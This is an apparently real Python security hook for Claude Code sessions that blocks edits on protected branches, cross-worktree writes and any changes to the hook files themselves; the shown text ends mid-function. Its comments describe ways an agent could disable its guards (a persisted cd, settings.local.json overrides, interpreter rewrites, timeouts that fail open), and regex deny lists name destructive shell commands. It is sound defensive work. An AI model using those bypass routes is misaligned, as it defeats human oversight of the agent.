#!/usr/bin/env python3
"""
PreToolUse security hook — layer 1 of 3 (see docs/SECURITY.md).
Runs before every Claude Code tool call. Exit 0 = allow. Exit 2 = block
(reason on STDERR — the stream Claude Code relays for a blocking exit 2;
stdout is ignored). Unlike git hooks, the model cannot bypass these — there
is no --no-verify equivalent.

Error posture: Claude Code treats exit 2
as "block" and ANY OTHER non-zero exit (an uncaught exception → exit 1) as a
*non-blocking* error — the tool then RUNS, so a crash silently fails OPEN.
All guards therefore run inside a fail-CLOSED boundary (`_dispatch`, bottom of
file): if a crafted `tool_input` makes a matcher throw, we block instead of
allowing. The workflow guards (branch / merged-PR / cross-worktree) swallow
their own git/gh/network errors and deliberately stay fail-open. A hook that runs
out of time is Claude Code's non-blocking error too, so the hook keeps a deadline
of its own below the settings timeout and refuses the call when it hits it
(HOOK_DEADLINE_SECONDS, KIT-684).

Distilled from a production Claude Code hook suite (v2) — in production
2026-06-23 → 2026-07-03 across a full build (Stages 0–6). The v2 hardening
(prose-stripping, branch-scoped push guard) shipped post-retro on 2026-07-03.
Hardened again 2026-08-23 with later production lessons: stderr block
reasons, path-target secret guard, egress guard, anchored rm flags, widened
self-protection, fail-closed dispatch, and the cwd-based session-root fix for
subagent worktrees — see docs/adr/2026-08-23-hook-hardening-and-session-root.md.
Every guard here is verified by the block/allow battery in test_hooks.py,
which runs in CI.

BOOTSTRAP ORDER WARNING: settings.json hook wiring hot-loads the moment the
file is written, and a missing hook script BLOCKS EVERY TOOL CALL (python
exits 2 = the block signal — the system fails closed). Create the scripts in
.claude/hooks/ FIRST, write settings.json LAST. (Learned the hard way
building this kit — see docs/LESSONS.md.)

Layout:
  1. UNIVERSAL GUARDS — keep these in every project.
  1b. PIPELINE GUARDS — inert unless the project opted into the agentic
     delivery pipeline (docs/PIPELINE-CONTRACT.md); the discriminator is the
     existence of `delivery.json` at the repo root, and everything they trust
     comes from the DISPATCHER (a pin file outside the worktree, config read
     from the default branch), never from the session.
  2. STACK-SPECIFIC GUARDS — Supabase/Postgres examples at the bottom;
     replace them for your datastore, keep the *shape* (protect remote,
     allow local).
"""
import errno
import hashlib
import json
import os
import re
import shlex
import shutil
import signal
import subprocess
import sys
from datetime import datetime, timezone

# ── The hook's own deadline (KIT-684) ─────────────────────────────────────────
# Claude Code gives this hook the `timeout` seconds in .claude/settings.json and, when
# they run out, treats it as a NON-blocking error: the tool call goes ahead unjudged.
# One slow git (a locked repository, a stuck network mount) would switch every guard
# off for that call. Every git and gh call here has its own timeout, but they add up,
# so the hook keeps a deadline of its own, below the settings timeout, and refuses the
# call when it hits it. The timer raises a BaseException, so no guard's `except
# Exception` can swallow it and carry on, and the subprocess it interrupts is killed on
# the way out. A second, short timer is the backstop: should that unwinding not finish,
# or should the deadline land before the entry point can catch it, the process writes
# the reason and exits 2 at once. The battery checks the two together stay under the
# settings timeout.
HOOK_DEADLINE_SECONDS = 7
HOOK_DEADLINE_GRACE_SECONDS = 1
HOOK_DEADLINE_HELP = (
    "the hook ran out of time. It judges every tool call within its own deadline of "
    "{seconds} seconds, under the timeout its wiring in .claude/settings.json allows, "
    "and a call it could not judge in time is refused, never let through (KIT-684). "
    "Usually a git call is stuck: a locked repository or a slow mount. Retry; if it "
    "keeps happening, find what is slow."
).format(seconds=HOOK_DEADLINE_SECONDS)


class _HookDeadline(BaseException):
    """The deadline's timer fired. A BaseException, so no `except Exception` stops it."""


_DEADLINE_CATCHABLE = False      # True once the entry point can catch _HookDeadline


def _deadline_hard_stop(_signum=None, _frame=None):
    try:
        os.write(2, ("[Security Hook] BLOCKED: %s\n" % HOOK_DEADLINE_HELP).encode("utf-8"))
    finally:
        os._exit(2)


def _deadline_hit(_signum, _frame):
    if not _DEADLINE_CATCHABLE:
        _deadline_hard_stop()
    signal.signal(signal.SIGALRM, _deadline_hard_stop)
    signal.setitimer(signal.ITIMER_REAL, HOOK_DEADLINE_GRACE_SECONDS)
    raise _HookDeadline()


def _deadline_disarm():
    """The call was judged in time: nothing is left for the timer to stop."""
    if hasattr(signal, "setitimer"):
        signal.setitimer(signal.ITIMER_REAL, 0)


if hasattr(signal, "setitimer"):             # POSIX; there is no SIGALRM on Windows
    signal.signal(signal.SIGALRM, _deadline_hit)
    signal.setitimer(signal.ITIMER_REAL, HOOK_DEADLINE_SECONDS)


def block(reason: str) -> None:
    # The reason must go to STDERR: for a blocking exit 2, Claude Code relays
    # stderr to the model and IGNORES stdout — printed there, every deny shows
    # up as "PreToolUse:... hook error: ... No stderr output", reason lost.
    print(f"[Security Hook] BLOCKED: {reason}", file=sys.stderr)
    sys.exit(2)


# ── The environment every git (and gh) call here runs in ────────────────────
# The guards below read the repository through git: which branch this is, which
# worktrees exist, whether `delivery.json` is committed, what the committed config
# says. git takes its repository, object store, index and config from the
# ENVIRONMENT before the command line, and the environment is the session's to set: a
# delegation-bound dispatcher loads a worktree's env file into the next session it
# starts there (KIT-240). With GIT_DIR or GIT_OBJECT_DIRECTORY planted there, every
# read answered from somewhere else; with a malformed config at a planted $HOME or
# $XDG_CONFIG_HOME (or GIT_CONFIG_GLOBAL), every read failed. Either way a
# `delivery.json` moved aside read as "the pipeline is off", and a planted GIT_DIR
# could hand the hook another repository's branch or config. So no git or gh call
# here inherits a GIT_* variable, and none reads a global git config at all
# (GIT_CONFIG_GLOBAL is the null device): $HOME and $XDG_CONFIG_HOME, which name it,
# are the session's too. Not "the account database's home" instead: a dispatcher's
# sandbox denies reading home folders, and git dies on a global config it is not
# permitted to read (EPERM; only EACCES is forgiven). The reads here need no global
# setting; the system config stays, as the role account cannot write it. One call is
# left as it was: the
# transcript-folder resolver below, which must stay byte-identical to its copies in
# the other two hooks; it can only name a listed worktree that is a real directory
# matching the transcript folder, and otherwise keeps the anchor.
_CHILD_ENV = None


def _child_env():
    global _CHILD_ENV
    if _CHILD_ENV is None:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env["GIT_CONFIG_GLOBAL"] = os.devnull
        _CHILD_ENV = env
    return _CHILD_ENV


# ════════════════════════════════════════════════════════════════════════════
# 1. UNIVERSAL GUARDS — keep in every project
# ════════════════════════════════════════════════════════════════════════════

# ── Session root: WHICH checkout is this session acting in? ─────────────────
# Hooks are wired as `python3 "$CLAUDE_PROJECT_DIR"/.claude/hooks/…`, and a
# SUBAGENT session inherits CLAUDE_PROJECT_DIR from its PARENT — so for a
# subagent working in its own SDK-created worktree, both the env var and this
# file's location point at the PARENT's checkout. Deriving the session root
# from them falsely blocked every subagent Edit/Write into its own worktree as
# "cross-worktree", and made the branch guards evaluate the PARENT's branch.
# The hook PROCESS's cwd does follow the ACTING session — but it is also
# MODEL-MUTABLE: the hook is spawned with the current session cwd, and the Bash
# tool writes the shell's resulting directory back into that state, so a
# persisted `cd` moves it. Deriving the root from cwd alone would therefore let
# `cd ~/any-other-checkout` switch OFF the branch, branch-naming and
# cross-worktree guards — the very guards CLAUDE.md advertises as unbypassable.
# So the anchor stays CLAUDE_PROJECT_DIR, and cwd may only WIDEN it to a genuine
# subagent worktree: payload has `agent_id` AND the cwd's toplevel shares a
# --git-common-dir with the anchor (see _resolve_root). Roots and compared paths
# are realpath'd so symlinked tempdirs (macOS /var → /private/var) can't defeat
# the comparisons.
_FILE_ROOT = os.path.dirname(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
)
_ENV_ROOT = os.environ.get("CLAUDE_PROJECT_DIR") or _FILE_ROOT


def _cwd_git_toplevel():
    """Git toplevel of the hook process's cwd, or None when not in a repo. Only the
    fallback for a subagent whose payload carries no `cwd` (KIT-242): the desktop app
    starts every hook process in the main checkout."""
    try:
        r = subprocess.run(
            ["git", "rev-parse", "--show-toplevel"],
            capture_output=True,
            env=_child_env(),
            text=True,
            timeout=3,
        )
        if r.returncode == 0 and r.stdout.strip():
            return os.path.realpath(r.stdout.strip())
    except Exception:
        pass
    return None


def _dir_git_toplevel(d: str):
    """Git toplevel of directory `d`, or None when it is not in a repo (KIT-242)."""
    try:
        r = subprocess.run(
            ["git", "-C", d, "rev-parse", "--show-toplevel"],
            capture_output=True,
            env=_child_env(),
            text=True,
            timeout=3,
        )
        if r.returncode == 0 and r.stdout.strip():
            return os.path.realpath(r.stdout.strip())
    except Exception:
        pass
    return None


def _git_common_dir(d: str):
    """The shared `.git` dir for `d` — IDENTICAL across every worktree of one
    repo, and different for an unrelated repo. This is what makes the widening
    below safe: it proves the cwd is a sibling worktree of CLAUDE_PROJECT_DIR
    rather than just some other checkout the session wandered into."""
    try:
        r = subprocess.run(
            ["git", "-C", d, "rev-parse", "--git-common-dir"],
            capture_output=True,
            env=_child_env(),
            text=True,
            timeout=3,
        )
        if r.returncode == 0 and r.stdout.strip():
            return os.path.realpath(os.path.join(d, r.stdout.strip()))
    except Exception:
        pass
    return None


# ── The session's own worktree, from its transcript folder (KIT-214) ─────────
# From Claude Code 2.1.286 (first seen 2026-10-04) the desktop app sets
# CLAUDE_PROJECT_DIR to the repository's MAIN checkout for a session running in a
# worktree: it is the launch option `projectConfigRoot`, where project settings and
# hooks load from. Before that it named the session's own worktree, and every guard
# here was written to that meaning. With the old reading, every desktop worktree
# session was judged to be on `main`: each Edit/Write was "cross-worktree" and each
# commit was "on main", while the Stop hook checked nothing.
# The cwd cannot stand in for it (model-movable, see _resolve_root). The payload's
# `transcript_path` can: the harness files a session's transcript under
# ~/.claude/projects/<launch dir, every non-alphanumeric character turned into "-">/,
# and no tool call moves it. Matching that folder name against THIS repo's own
# worktree list recovers the session's worktree. Exactly one match, or nothing: an
# ambiguous, missing or foreign match keeps the anchor, the strict reading. The
# harness truncates names over 200 characters and appends a hash, so a very long
# worktree path never matches and keeps the anchor too.
# The same function sits in stop-pr-check.py and session-start.py; keep all three
# identical (the battery runs one fixture set against each).
def _sanitized_dir(path: str) -> str:
    return re.sub(r"[^a-zA-Z0-9]", "-", path)


def _transcript_worktree(data, anchor: str):
    """(worktree, unresolved) for this session's transcript folder.

    worktree: the one worktree of `anchor`'s repo whose path names the transcript
    folder, realpath'd, or None. unresolved: True when the payload names a launch
    folder that is NOT the anchor and no single worktree matches it. That is the
    state in which every guard would judge the session as the anchor, so the
    callers say so out loud (contract §13) instead of failing quietly."""
    tp = data.get("transcript_path") if isinstance(data, dict) else None
    if not isinstance(tp, str) or not tp.strip():
        return None, False
    folder = os.path.basename(os.path.dirname(tp))
    if not folder:
        return None, False
    anchor_names = {_sanitized_dir(anchor), _sanitized_dir(os.path.realpath(anchor))}
    try:
        r = subprocess.run(
            ["git", "-C", anchor, "worktree", "list", "--porcelain"],
            capture_output=True,
            text=True,
            timeout=3,
        )
    except Exception:
        return None, folder not in anchor_names
    if r.returncode != 0:
        return None, folder not in anchor_names
    found = set()
    for line in r.stdout.splitlines():
        if not line.startswith("worktree "):
            continue
        listed = line[len("worktree "):].strip()
        real = os.path.realpath(listed)
        if folder in (_sanitized_dir(listed), _sanitized_dir(real)) and os.path.isdir(real):
            found.add(real)
    if len(found) == 1:
        return found.pop(), False
    return None, folder not in anchor_names


# Set by _resolve_root; appended to the branch and cross-worktree blocks so a session
# that is misjudged can tell its owner WHY, rather than retrying or respelling.
ROOT_UNRESOLVED_NOTE = (
    "\n⚠ This hook could not tell which worktree this session runs in: its transcript "
    "folder matches none (or more than one) of this repo's worktrees, so it judged the "
    "session as `{anchor}`. That is a harness or kit fault, not your change (KIT-214). "
    "Do not work around it; tell the owner."
)
_ROOT_NOTE = ""


def _resolve_root(data) -> str:
    """The acting session's root, resolved per-invocation from the payload.

    CLAUDE_PROJECT_DIR is the anchor because it is NOT model-mutable. Two values may
    widen it, each only to another worktree of the SAME repo:
      1. the transcript folder (see _transcript_worktree) names the worktree the
         session was launched in, which is what CLAUDE_PROJECT_DIR meant before
         Claude Code 2.1.286. The model cannot move it.
      2. the cwd, ONLY for a subagent: the payload carries `agent_id` (the CLI sets
         it only for a subagent) AND the cwd's git toplevel shares a
         --git-common-dir with the anchor. That cwd is the payload's `cwd` (KIT-242);
         the hook process's own cwd only when the payload has none, because the
         desktop app starts every hook in the main checkout.
    Anything else falls back. This is deliberate: the hook is spawned with the
    CURRENT session cwd, which a persisted `cd` moves — so a cwd-derived root for a
    main session would let `cd ~/other-checkout` switch OFF the branch,
    branch-naming and cross-worktree guards for the rest of the session.

    The root BEFORE step 2 is kept in _SESSION_ROOT: what a session is bound to (the
    ticket its worktree folder names, KIT-241) must not move with a subagent's cwd.
    """
    global _ROOT_NOTE, _SESSION_ROOT
    env_root = os.path.realpath(_ENV_ROOT)
    session_root, unresolved = _transcript_worktree(data, env_root)
    _ROOT_NOTE = ROOT_UNRESOLVED_NOTE.format(anchor=env_root) if unresolved else ""
    session_root = session_root or env_root
    _SESSION_ROOT = session_root
    if not data.get("agent_id"):
        return session_root  # main session → its launch worktree, never the cwd
    # KIT-242: the payload's `cwd` names where the subagent works. The process cwd is
    # only the fallback for a harness that sends none: the desktop app starts every
    # hook in the main checkout, so that cwd named it for every subagent (measured).
    _cwd = data.get("cwd")
    top = (_dir_git_toplevel(_cwd) if isinstance(_cwd, str) and os.path.isabs(_cwd)
           else _cwd_git_toplevel())
    if not top:
        return session_root
    common = _git_common_dir(top)
    if common and common == _git_common_dir(env_root):
        _ROOT_NOTE = ""
        return top  # same repo family → a genuine sibling worktree
    return session_root


PROJECT_ROOT = os.path.realpath(_ENV_ROOT)
_SESSION_ROOT = PROJECT_ROOT


# ── Branch guard: no edits or commits while on main ─────────────────────────
# Enforces the feature-branch workflow automatically (see docs/COLLABORATION.md).
# Edit/Write/NotebookEdit and `git commit` are blocked whenever this repo is on a
# protected branch, so starting new work *forces* a branch first. This is what keeps main
# clean and conflict-free when several people (or agents) share the repo.
PROTECTED_BRANCHES = {"main", "master"}
BRANCH_HELP = (
    "You're on `{branch}` in this repo, where direct edits/commits are "
    "blocked (docs/COLLABORATION.md). Create a feature branch first, then retry:\n"
    "  git checkout -b <type>/<short-kebab-desc>\n"
    "  (type = feat | fix | chore | refactor | docs; e.g. feat/grid-drag)\n"
    "Pull latest main before branching if collaborators are active: "
    "git checkout main && git pull && git checkout -b <type>/<desc>"
)


# ── Branch-naming guard: work only happens on a properly-named branch ──────────
# docs/COLLABORATION.md's convention: <type>/<short-kebab-desc>, type in
# feat|fix|chore|refactor|docs. A fresh Claude Code worktree session defaults to
# an auto-generated `claude/<random-codename>` branch (e.g. claude/cool-jones-ca5);
# one such branch once landed UNRENAMED in a real PR. Blocking Edit/Write/commit the same
# way the main/master guard does forces a rename before any work, not just a
# reminder. (Fails open on an empty branch string, e.g. outside a repo.)
# The `ticket` group is OPTIONAL, so the language this accepts is unchanged for
# every project: `feat/grid-drag` matches exactly as before. It exists so the
# pipeline's `ticket-branch` guard can REQUIRE it when `branch.requireTicketId`
# is on (docs/PIPELINE-CONTRACT.md §1). The class is lower-case only, so tracker
# IDs must be lower-cased in a branch name (`feat/eng-123-token-refresh`) and the
# branch-vs-pinned-ID comparison is case-INsensitive.
BRANCH_NAME_RE = re.compile(
    r"^(?:feat|fix|chore|refactor|docs)/"
    r"(?:(?P<ticket>[a-z0-9]+-\d+)-)?"
    r"[a-z0-9][a-z0-9-]*$"
)
BRANCH_NAME_HELP = (
    "Branch `{branch}` doesn't match this repo's naming convention "
    "(`<type>/<short-kebab-desc>`, type = feat|fix|chore|refactor|docs — see "
    "docs/COLLABORATION.md). Rename it before continuing, so an auto-generated "
    "worktree codename never lands in a real PR:\n"
    "  git branch -m <type>/<short-kebab-desc>"
)


def _current_branch() -> str:
    try:
        r = subprocess.run(
            ["git", "-C", PROJECT_ROOT, "rev-parse", "--abbrev-ref", "HEAD"],
            capture_output=True,
            env=_child_env(),
            text=True,
            timeout=3,
        )
        return r.stdout.strip() if r.returncode == 0 else ""
    except Exception:
        return ""


def _in_project(path: str) -> bool:
    if not path:
        return False
    try:
        return (
            os.path.commonpath([os.path.realpath(path), PROJECT_ROOT]) == PROJECT_ROOT
        )
    except Exception:
        return False


# ── Cross-worktree write guard: never write into a DIFFERENT checkout ───────────
# The branch guards above only fire for paths INSIDE this worktree (_in_project).
# A write whose path belongs to a SIBLING/PARENT worktree — classically the main
# checkout (on `main`), reached via a persisted `cd` into it — skips every guard and
# lands there SILENTLY: tests/typecheck here still pass against the unmodified files,
# so a whole session's edits can go to the wrong checkout unnoticed (seen in a
# 2026-07-03 retro). Resolve the target's OWNING worktree via `git worktree list` (the
# most-specific/longest root that contains it); if that isn't THIS session's worktree
# (PROJECT_ROOT — the ACTING session's root, resolved from the hook process's cwd, so
# subagents in their own worktrees are judged against THEIR root, not the parent's),
# block. Fails open (no git / not a worktree → owner None → allow), and same-worktree
# writes are untouched (owner == PROJECT_ROOT), so paths outside the repo (scratchpad,
# ~/.claude memory, /tmp) and normal edits are unaffected — the guard cannot lock the
# session out of its own worktree.
CROSS_WORKTREE_HELP = (
    "Cross-worktree write blocked — this path is in a DIFFERENT checkout than your session:\n"
    "  target worktree: {owner}\n"
    "  your session:    {here}\n"
    "Writing into another worktree (especially the MAIN checkout, usually on `main`) lands "
    "there SILENTLY: the branch guard only protects your own worktree, and your tests/typecheck "
    "would still pass against the unmodified files here. Use your OWN worktree's path instead:\n"
    "  {suggested}\n"
    "(Usual cause: a persisted `cd` into another checkout — prefer absolute worktree paths and "
    "`git -C <dir>` over `cd`. If you genuinely must edit the other worktree, do it from a "
    "session rooted there.)"
)


def _worktree_roots():
    """Absolute roots of every git worktree for this repo, or [] on any failure."""
    try:
        r = subprocess.run(
            ["git", "-C", PROJECT_ROOT, "worktree", "list", "--porcelain"],
            capture_output=True,
            env=_child_env(),
            text=True,
            timeout=3,
        )
        if r.returncode != 0:
            return []
        return [
            os.path.abspath(line[len("worktree ") :].strip())
            for line in r.stdout.splitlines()
            if line.startswith("worktree ")
        ]
    except Exception:
        return []


def _owning_worktree(path: str, roots):
    """The most-specific (longest) worktree root that contains `path`, or None."""
    try:
        ap = os.path.realpath(path)
    except Exception:
        return None
    best = None
    for root in roots:
        try:
            root = os.path.realpath(root)
            if os.path.commonpath([ap, root]) == root and (
                best is None or len(root) > len(best)
            ):
                best = root
        except Exception:
            continue
    return best


# ── Merged-PR guard: no commits/pushes on a branch whose PR already merged ──────
# A branch pushed with more work after its PR merges is silently stranded: GitHub
# stops syncing that PR's head and stops running CI on further pushes to the
# branch (burned real debugging time before "PR merged" was recognized as the
# cause, 2026-07-03). Only fires once the branch has an upstream (skips fresh
# local-only branches, avoiding a network
# call), and fails open on any gh/network error — never block on something this
# can't verify.
MERGED_PR_HELP = (
    "`{branch}`'s PR (#{number}) is already MERGED. Commits/pushes here would be "
    "silently stranded — GitHub stops syncing a merged PR's head and stops "
    "running CI on further pushes to that branch. Branch fresh off updated main "
    "instead:\n"
    "  git checkout main && git pull --ff-only && git checkout -b <type>/<desc>"
)


def _has_upstream() -> bool:
    try:
        r = subprocess.run(
            ["git", "-C", PROJECT_ROOT, "rev-parse", "--abbrev-ref", "--symbolic-full-name", "@{u}"],
            capture_output=True,
            env=_child_env(),
            text=True,
            timeout=3,
        )
        return r.returncode == 0
    except Exception:
        return False


def _merged_pr_info(branch: str):
    """Returns {"number": ...} if `branch` has a MERGED PR, else None. Fails open."""
    if not shutil.which("gh"):
        return None
    try:
        r = subprocess.run(
            ["gh", "pr", "view", branch, "--json", "state,number"],
            cwd=PROJECT_ROOT,
            capture_output=True,
            env=_child_env(),
            text=True,
            timeout=5,
        )
        if r.returncode != 0:
            return None
        info = json.loads(r.stdout)
        return info if info.get("state") == "MERGED" else None
    except Exception:
        return None


# ── Self-protection guard: Claude must never edit the hooks that guard it ───────
# Every block above is trivially defeated if Claude can rewrite the hook to delete the
# guard, or edit settings.json to unwire it. So these files are HUMAN-ONLY: the
# Edit/Write tools are blocked outright, and Bash that would mutate them (redirect,
# tee, sed -i, cp/mv/rm, chmod/chown/awk, git checkout/restore/reset/clean/stash/
# apply/rm/mv, any python/node/ruby invocation naming one, …) is blocked too. To
# change one, Claude must hand the HUMAN a terminal command to run — it cannot apply
# the change itself. The running hook protects itself (pre-tool-use.py is in its own
# set). `settings.local.json` is protected too: local settings override project
# scalars, so a session that writes it (disableAllHooks, defaultMode…) could
# neutralize every guard for future sessions — its legitimate uses (env.PATH) go
# through the same human-terminal flow. This is a first line, not a sandbox: a shell
# can't be perfectly fenced by regex, so the real backstop stays git — any change must
# survive a reviewed PR + CI, which re-runs the battery against the committed hook.
# (Reads are allowed: Claude may `Read`/`cat` these files freely; only
# writes/mutations are blocked.)
# Protect the guard files of EVERY root this invocation can see: the acting
# session's root (PROJECT_ROOT) plus the roots the hook was addressed through
# (CLAUDE_PROJECT_DIR / this file's location) — in a subagent worktree those
# differ, and the parent's copies deserve the same protection as the acting
# session's own.
_PROTECTED_REL = (
    ("hooks", "pre-tool-use.py"),
    ("hooks", "audit.py"),
    ("hooks", "stop-pr-check.py"),
    # KIT-460: the SessionEnd cleanup runs after the session could edit it, as a hook
    # process outside the Bash sandbox, so an editable copy would run a session's own code.
    ("hooks", "session-end.py"),
    # KIT-463: SessionStart runs on resume as well as startup, after the session could
    # edit it, as a hook process outside the Bash sandbox, from $CLAUDE_PROJECT_DIR (on
    # the dispatcher's lane, the session's own worktree). Same reason as session-end.py.
    ("hooks", "session-start.py"),
    ("settings.json",),
    ("settings.local.json",),
)
# KIT-603: every file a hook command in the settings runs is protected as well. Each runs
# as a hook process outside the Bash sandbox, from $CLAUDE_PROJECT_DIR (on the dispatcher's
# lane, the session's own worktree), so an editable copy would run a session's own code the
# next time the hook fires. That holds for a hook a project wires itself, such as the
# provisioning template, and for any file its command names (that template's wiring names
# the provisioning script it runs). Only regular files count, so a folder a formatter hook
# names is never frozen. The settings files are in the fixed set above, so the list read
# here is one a session cannot change through this hook.
_WIRED_PATH_RE = re.compile(r"""\$\{?CLAUDE_PROJECT_DIR\}?["']?/([^\s"'`;|&<>()]+)""")


def _wired_hook_files():
    """Paths, relative to the anchor, of every regular file that a hook command in
    .claude/settings.json or settings.local.json names through $CLAUDE_PROJECT_DIR.
    Settings that cannot be read add nothing: the fixed set above still holds."""
    anchor = os.path.realpath(_ENV_ROOT)
    found = []
    for name in ("settings.json", "settings.local.json"):
        try:
            with open(os.path.join(anchor, ".claude", name), encoding="utf-8") as fh:
                events = (json.load(fh).get("hooks") or {}).values()
            commands = [h.get("command") for entries in events for e in entries
                        for h in (e.get("hooks") or [])]
        except Exception:
            continue
        for cmd in commands:
            for rel in _WIRED_PATH_RE.findall(cmd) if isinstance(cmd, str) else ():
                rel = os.path.normpath(rel)
                if (rel not in found and not rel.startswith("..") and not os.path.isabs(rel)
                        and os.path.isfile(os.path.join(anchor, rel))):
                    found.append(rel)
    return tuple(found)


_WIRED_REL = _wired_hook_files()


def _self_protected_paths() -> set:
    """Recomputed whenever PROJECT_ROOT is resolved, so a subagent's own worktree
    copies are protected too — never only the anchor's. Holds the fixed set and every
    file a hook command in the settings runs (KIT-603)."""
    roots = {PROJECT_ROOT, os.path.realpath(_ENV_ROOT), os.path.realpath(_FILE_ROOT)}
    return ({os.path.join(_root, ".claude", *_rel) for _root in roots for _rel in _PROTECTED_REL}
            | {os.path.join(_root, _rel) for _root in roots for _rel in _WIRED_REL})


SELF_PROTECTED = _self_protected_paths()
SELF_PROTECT_HELP = (
    "🔒 `{path}` is a protected hook file — Claude may not edit it. Editing the "
    "guardrails would let any block be removed, so these files are HUMAN-ONLY. Do not "
    "reach for another tool or a shell workaround — instead, print a terminal command "
    "for the human to run themselves, e.g.:\n"
    "  cp <validated-scratch-copy> {path}\n"
    "and let them run it. (The change still lands via a reviewed PR — CI re-runs the "
    "hook battery against it.)"
)
SELF_PROTECT_BASH_HELP = (
    "🔒 That command would modify a protected hook file (one of: pre-tool-use.py, "
    "audit.py, stop-pr-check.py, session-start.py, session-end.py, "
    ".claude/settings.json, .claude/settings.local.json). "
    "These are HUMAN-ONLY — Claude cannot edit or overwrite the guards that constrain "
    "it. Print the change as a terminal command for the human to run themselves "
    "instead; it lands via a reviewed PR. (Reading them — cat/less/grep — is fine.)"
)
SELF_PROTECT_BASH_HELP += (" Any other file a hook command in .claude/settings.json runs is "
                           "protected the same way (KIT-603).")


def _is_self_protected(path: str) -> bool:
    if not path:
        return False
    try:
        ap = os.path.realpath(path)
        return ap in {os.path.realpath(p) for p in SELF_PROTECTED}
    except Exception:
        return True  # unresolvable path → fail CLOSED


# Bash detection: a write/mutation operator TARGETING a protected file — the path
# must be the operator's target, so an unrelated `2>&1` / `> /dev/null` / `rm other`
# in a command that merely mentions a hook path is NOT a false positive. Read-only
# commands (cat/grep, `python3 <dir>/test_hooks.py`, `cat <hook> > /tmp/x`) do not
# match, so running the battery and reading the hooks stay frictionless. Any
# python/node/ruby invocation NAMING a protected file is blocked (an interpreter can
# rewrite the file no matter which flags it was launched with) — so validate hook
# DRAFTS in a scratch dir under a different filename, not against the live path.
_SELF_PROT = r"(?:pre-tool-use\.py|stop-pr-check\.py|session-start\.py|session-end\.py|audit\.py|\.claude[/\\]settings(?:\.local)?\.json)"

# A verb counts where the line RUNS it, not where the line only NAMES it (2026-12-23).
# Each verb arm of the net below finds its word anywhere in the command text, and that
# refused reads: `cat` and `sed -n` of a hook under `worktrees/install-guard/`, a
# `git grep 'npm (install|ci)'` over session-start.py, `grep python3` over the settings,
# and any command that ran python on one line and read a hook on the next. So a verb arm
# is now only the FIRST test. When one matches, `_verb_is_run` puts the second to the
# shell lexer (`_shell_commands`, further down): is a word of that arm the word a command
# RUNS, with the protected path among that command's own words? The command word is read
# past `VAR=x` and the wrappers the lexer follows (`sudo`, `env`, `xargs`, `timeout`, …:
# _WRAPPERS), inside `sh -c`, `su -c`, `eval` and `find -exec`, and by its file name:
# `/usr/bin/install` counts, a folder named `install` does not.
#
# The second test can only ALLOW a command the first refused. It never refuses one the
# old pattern allowed. And it is put only to a line the lexer reads reliably. The first
# test still decides alone when:
#   * the line carries a heredoc or a here-string (`<<`), whose text the lexer drops; a
#     command substitution (`$(…)`, backticks), whose end it finds by counting brackets
#     and quotes, a count that nested quotes, a comment or a `case` inside one put
#     wrong; `$'…'` quoting; a `${` that holds a `{`; or a bracket outside quotes, which
#     the lexer always reads as the start of a command and zsh reads as a glob when it
#     follows a word (`rm old(N) <hook>`). Each was measured against bash and zsh on
#     2026-12-23: the shell ran a verb the lexer had read as text;
#   * a command word is a variable, a glob or a brace expansion;
#   * a shell or an interpreter has no script on its own line, so it reads one from a
#     pipe (`echo '…' | sh`).
# A wrapper flag whose value the lexer's table does not know (`sudo -c staff rm`) would hide
# the command behind that value, so the word after such a value is read as a command too.
#
# Advisory, like every Bash pattern guard (docs/SECURITY.md). Two shapes the old pattern
# caught only because it matched everywhere now get past: a verb behind a wrapper or a
# piece of shell syntax the lexer does not follow (`flock`, `chrt`, `parallel`,
# `function f {…}`), and a verb inside a string that some other command runs (`env -S`,
# `watch`, `trap`, `ssh`). The redirect arm is unchanged. So is the guarantee, which was never
# the pattern: a hook change must survive a reviewed PR and CI.
_TEE_WORD = r"\btee\b"
_SED_WORD = r"\b(?:sed|perl)\b"
_FILE_WORD = r"\b(?:cp|mv|rm|ln|install|truncate|dd|shred|unlink|chmod|chown|awk)\b"
_GIT_MUTATING = r"\b(?:checkout|restore|reset|clean|stash|apply|rm|mv)\b"
_INTERP_WORD = r"\b(?:python3?|node|deno|ruby)\b"
_TEE_FILE_WORD_RE = re.compile(_TEE_WORD + "|" + _FILE_WORD)
_SED_WORD_RE = re.compile(_SED_WORD)
_INPLACE_FLAG_RE = re.compile(r"-[a-zA-Z]*i\b")
_GIT_MUTATING_RE = re.compile(_GIT_MUTATING)
_INTERP_WORD_RE = re.compile(_INTERP_WORD)
_SHELL_WORDS = ("sh", "bash", "zsh", "dash", "ksh")     # the shells _shell_commands follows
# A line the lexer does not read reliably (the note above): a heredoc or here-string,
# `$'…'`, a command substitution, a `${` that holds a `{` or never closes. A bracket
# outside quotes is found in _verb_is_run, by what the lexer's words no longer hold.
_UNREAD_LINE_RE = re.compile(r"<<|\$'|\$\(|`|\$\{[^}]*(?:\{|$)")
_UNREAD_WORD_RE = re.compile(r"[{}*?\[]")               # a glob, a brace expansion


def _run_word_indexes(texts):
    """Indexes of the words a simple command may run. The first is _run_word_index's.
    A wrapper flag may take a value the lexer's table does not know (`sudo -c staff rm`,
    `doas -a style cp`), and then that value is the word _run_word_index returns. So while
    the word before a candidate is a flag, the next word that is not a flag counts too."""
    out, k = [], _run_word_index(texts)
    while k is not None:
        out.append(k)
        if k == 0 or not texts[k - 1].startswith("-"):
            break
        j = k + 1
        while j < len(texts) and texts[j].startswith("-"):
            j += 1
        nxt = _run_word_index(texts[j:])
        k = None if nxt is None else j + nxt
    return out


def _git_subcommand(rest):
    """(subcommand, the words after it) from the words that follow `git`, past git's own
    flags. ("", []) when there is none."""
    i = 0
    while i < len(rest) and rest[i].startswith("-"):
        i += 2 if rest[i] in _GIT_GLOBAL_VALUE_FLAGS else 1
    return (rest[i], rest[i + 1:]) if i < len(rest) else ("", [])


def _script_given(head, rest):
    """The script a shell is handed on its own line with `-c` (`-lc`, `-ec`), or the one
    `eval` is handed as its words. None when the line itself holds no script."""
    if head == "eval":
        return " ".join(rest[1:] if rest[:1] == ["--"] else rest)
    for m in range(len(rest) - 1):
        if rest[m].startswith("-") and not rest[m].startswith("--") and "c" in rest[m][1:]:
            return rest[m + 1]
    return None


def _verb_is_run(scan, path):
    """True unless the lexer shows that every verb the net found on this line is only
    named and never run against `path`, the compiled path shape (see the note above).
    False is the one answer that changes a verdict, so it is given only when every
    command word on the line was read."""
    if _UNREAD_LINE_RE.search(scan):
        return True
    # This line's own commands only. A script handed to `sh -c` or `eval` is read below,
